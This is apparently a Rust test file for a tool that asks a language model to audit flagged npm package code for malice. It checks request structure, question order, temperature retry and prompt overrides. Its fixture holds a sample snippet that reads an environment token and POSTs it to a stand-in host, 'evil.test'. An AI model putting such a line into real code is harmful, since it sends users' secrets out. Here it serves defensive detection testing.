use super::super::questions::{
    build_request as build_systemone_request, default_questions, AuditUnit, PackageState,
    ResolvedQuestion,
};
use super::*;
use serde_json::json;

mod response_tests;

fn resolved() -> Vec<ResolvedQuestion> {
    default_questions()
}

fn package() -> PackageState {
    PackageState {
        name: "left-padder".into(),
        version: "1.4.2".into(),
        ecosystem: "npm".into(),
        how_it_runs: "Node.js package. Install-time lifecycle scripts run.".into(),
        declared_summary: "Pads strings on the left".into(),
        declared_author: "(none declared)".into(),
        declared_repository: "https://example.test/left-padder".into(),
        verified_trusted_publisher: "no".into(),
    }
}

fn unit() -> AuditUnit {
    AuditUnit {
        id: "slice-0".into(),
        file_path: "package/lib/index.js".into(),
        language: "javascript".into(),
        start_line: 3,
        end_line: 9,
        trigger_reason: "Environment data reaches a network sink".into(),
        sources: vec!["process.env".into()],
        sinks: vec!["https.request".into()],
        code: "const token = process.env.TOKEN;\nfetch('https://evil.test', {method: 'POST', body: token});\n".into(),
        code_truncated: false,
        strong_static_linked: false,
        swept: false,
    }
}

/// The serialized SystemOne request one chat request is built from.
fn systemone_body(questions: &[ResolvedQuestion]) -> Vec<u8> {
    let unit = unit();
    let package = package();
    let parts = [unit.code.clone()];
    let request = build_systemone_request("chat-model", &package, &unit, &parts, 0, questions);
    serde_json::to_vec(&request).unwrap()
}

#[test]
fn the_chat_request_carries_the_model_state_and_every_question() {
    let questions = resolved();
    let body = build_request(
        "chat-model",
        0.0,
        None,
        &systemone_body(&questions),
        &questions,
    )
    .unwrap();
    let doc: Value = serde_json::from_slice(&body).unwrap();

    assert_eq!(doc["model"], json!("chat-model"));
    assert_eq!(doc["temperature"], json!(0.0));
    let messages = doc["messages"].as_array().unwrap();
    assert_eq!(messages.len(), 2);
    assert_eq!(messages[0]["role"], json!("system"));
    assert_eq!(messages[1]["role"], json!("user"));

    let system = messages[0]["content"].as_str().unwrap();
    for q in &questions {
        assert!(
            system.contains(&format!("Question: {}", q.id)),
            "system names {}",
            q.id
        );
        assert!(
            system.contains(&q.instructions),
            "system carries {} instructions",
            q.id
        );
        assert!(
            system.contains(&q.yes),
            "system carries {} yes criteria",
            q.id
        );
        assert!(
            system.contains(&q.no),
            "system carries {} no criteria",
            q.id
        );
    }
    assert!(
        system.contains("{\"answers\""),
        "system shows the answer contract"
    );

    let user = messages[1]["content"].as_str().unwrap();
    let state: Value = serde_json::from_str(user).unwrap();
    assert_eq!(state["package"]["name"], json!("left-padder"));
    assert_eq!(
        state["why_static_analysis_flagged_it"],
        json!("Environment data reaches a network sink")
    );
    assert!(state["code"]
        .as_str()
        .unwrap()
        .contains("process.env.TOKEN"));
}

#[test]
fn an_arranged_set_is_rendered_in_arrangement_order() {
    let questions = vec![
        ResolvedQuestion {
            id: "malicious_overall".into(),
            maps_to: Some("malicious_overall"),
            instructions: "Is `code` malicious?".into(),
            yes: "It acts against the installer".into(),
            no: "Ordinary library code".into(),
        },
        ResolvedQuestion {
            id: "my_custom_probe".into(),
            maps_to: None,
            instructions: "Custom instructions.".into(),
            yes: "Custom yes.".into(),
            no: "Custom no.".into(),
        },
    ];
    let body = build_request("m", 0.0, None, &systemone_body(&questions), &questions).unwrap();
    let doc: Value = serde_json::from_slice(&body).unwrap();
    let system = doc["messages"][0]["content"].as_str().unwrap();
    let broad = system.find("Question: malicious_overall").unwrap();
    let custom = system.find("Question: my_custom_probe").unwrap();
    assert!(
        broad < custom,
        "the arrangement's order is the render order"
    );
}

#[test]
fn a_configured_temperature_is_carried_and_can_be_dropped_for_one_retry() {
    let questions = resolved();
    let body = build_request(
        "chat-model",
        0.7,
        None,
        &systemone_body(&questions),
        &questions,
    )
    .unwrap();
    let doc: Value = serde_json::from_slice(&body).unwrap();
    assert_eq!(doc["temperature"], json!(0.7));

    let without = without_temperature(&body).unwrap();
    let doc: Value = serde_json::from_slice(&without).unwrap();
    assert!(doc.get("temperature").is_none(), "the field is gone");
    assert_eq!(doc["model"], json!("chat-model"));
    assert_eq!(doc["messages"], {
        let original: Value = serde_json::from_slice(&body).unwrap();
        original["messages"].clone()
    });

    assert!(without_temperature(b"not json").is_none());
}

#[test]
fn a_system_prompt_override_replaces_the_default_but_keeps_the_questions() {
    let questions = resolved();
    let body = build_request(
        "chat-model",
        0.0,
        Some("Custom reviewer voice. Questions:\n\n{questions}"),
        &systemone_body(&questions),
        &questions,
    )
    .unwrap();
    let doc: Value = serde_json::from_slice(&body).unwrap();
    let system = doc["messages"][0]["content"].as_str().unwrap();
    assert!(system.starts_with("Custom reviewer voice."));
    assert!(system.contains("Question: malicious_overall"));
}
